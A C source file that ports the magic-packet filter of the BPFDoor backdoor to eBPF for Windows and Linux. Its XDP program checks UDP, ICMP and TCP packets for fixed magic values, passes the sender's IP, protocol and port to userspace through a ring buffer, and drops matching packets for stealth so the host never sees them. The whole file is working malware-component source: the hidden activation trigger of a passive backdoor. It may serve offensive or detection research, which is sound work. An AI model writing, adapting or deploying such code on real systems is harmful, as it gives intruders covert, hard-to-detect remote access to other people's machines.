// SPDX-License-Identifier: MIT
/**
 * eBPF adaptation of BPFDoor filter for Windows (and Linux)
 * 
 * This eBPF program mimics the cBPF filter in BPFDoor, identifying magic packets
 * in UDP, ICMP, and TCP protocols. Instead of passing to a raw socket, it captures 
 * the event and sends it to userspace via an eBPF ring buffer.
 */

#include <stdint.h>
#include <stddef.h>

#ifndef SEC
#define SEC(name) __attribute__((section(name), used))
#endif

/* Define eBPF type aliases */
typedef uint8_t __u8;
typedef uint16_t __u16;
typedef uint32_t __u32;
typedef uint64_t __u64;

#ifdef __linux__

#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

#else /* Windows — eBPF for Windows SDK */

#undef SEC
#include "bpf_helpers.h"

/* XDP action values - Windows eBPF SDK values: PASS=1, DROP=2 */
#ifndef XDP_PASS
#define XDP_PASS 1
#endif
#ifndef XDP_DROP
#define XDP_DROP 2
#endif

struct xdp_md {
    void  *data;
    void  *data_end;
    void  *data_meta;
    __u32  ingress_ifindex;
};

#endif

/* Magic values derived from original cBPF */
#define MAGIC_UDP_ICMP 0x7255
#define MAGIC_TCP 0x5293

/* Ring buffer for sending magic packet events to userspace */
struct {
    __uint(type, BPF_MAP_TYPE_RINGBUF);
    __uint(max_entries, 4096);
} bpfdoor_events SEC(".maps");

struct magic_event {
    __u32 src_ip;
    __u8 protocol;
    __u16 port;
} __attribute__((packed));

SEC("xdp")
int bpfdoor_filter_xdp(struct xdp_md* ctx) {
    void* data = (void*)(long)ctx->data;
    void* data_end = (void*)(long)ctx->data_end;

    unsigned char* pkt = data;

    /* Ethernet header bounds check (14 bytes) */
    if (data + 14 > data_end)
        return XDP_PASS;

    /* Check ETH_P_IP (0x0800) */
    if (pkt[12] != 0x08 || pkt[13] != 0x00)
        return XDP_PASS;

    /* Basic IP header bounds check (20 bytes) */
    if (data + 34 > data_end)
        return XDP_PASS;

    __u8 ip_hl = (pkt[14] & 0x0F) * 4;
    
    if (ip_hl < 20 || ip_hl > 60)
        return XDP_PASS;

    /* Full IP header bounds check */
    if (data + 14 + ip_hl > data_end)
        return XDP_PASS;

    __u8 ip_p = pkt[23];
    bpf_printk("Packet received: protocol %u", ip_p);

    /* Check IP fragment offset - drop fragmented packets */
    __u16 ip_off = (pkt[20] << 8) | pkt[21];
    if (ip_off & 0x1FFF)
        return XDP_PASS;

    /* Extract source IP */
    __u32 src_ip = *(volatile __u32 *)(pkt + 26);

    int match = 0;
    __u16 magic = 0;
    __u16 port = 0;

    unsigned char* payload = pkt + 14 + ip_hl;
    unsigned char* p_end = (unsigned char*)data_end;

    if (ip_p == 17) { /* UDP */
        if (payload + 10 > p_end)
            return XDP_PASS;

        magic = (payload[8] << 8) | payload[9];
        // Read port as host-endian number
        port = (payload[0] << 8) | payload[1];
        
        bpf_printk("UDP: Port %u, Magic 0x%x", (__u32)port, (__u32)magic);

        if (magic == MAGIC_UDP_ICMP) {
            bpf_printk("UDP MAGIC MATCH!");
            match = 1;
        }
    } 
    else if (ip_p == 1) { /* ICMP */
        if (payload + 10 > p_end)
            return XDP_PASS;

        if (payload[0] != 8)
            return XDP_PASS;

        magic = (payload[8] << 8) | payload[9];
        port = 0; // ICMP has no port
        bpf_printk("ICMP: Magic 0x%x", (__u32)magic);
        
        if (magic == MAGIC_UDP_ICMP) {
            bpf_printk("ICMP MAGIC MATCH!");
            match = 1;
        }
    } 
    else if (ip_p == 6) { /* TCP */
        if (payload + 20 > p_end)
            return XDP_PASS;

        __u8 tcp_hl = ((payload[12] & 0xF0) >> 4) * 4;
        if (tcp_hl < 20 || tcp_hl > 60)
            return XDP_PASS;

        unsigned char *tcp_payload = payload + tcp_hl;
        if (tcp_payload + 2 > p_end)
            return XDP_PASS;

        magic = (tcp_payload[0] << 8) | tcp_payload[1];
        // Read source port as host-endian number
        port = (payload[0] << 8) | payload[1];
        bpf_printk("TCP: Port %u, Magic 0x%x", (__u32)port, (__u32)magic);

        if (magic == MAGIC_TCP) {
            bpf_printk("TCP MAGIC MATCH!");
            match = 1;
        }
    }

    /* Send event if magic matched */
    if (match) {
        struct magic_event event = {0}; // Zero-initialize entire struct including padding
        event.src_ip = src_ip;
        event.protocol = ip_p;
        event.port = port;
        
        bpf_ringbuf_output(&bpfdoor_events, &event, sizeof(event), 0);
        
        /* Drop the packet so it doesn't reach the OS (stealth) */
        return XDP_DROP; 
    }

    return XDP_PASS;
}

char _license[] SEC("license") = "MIT";
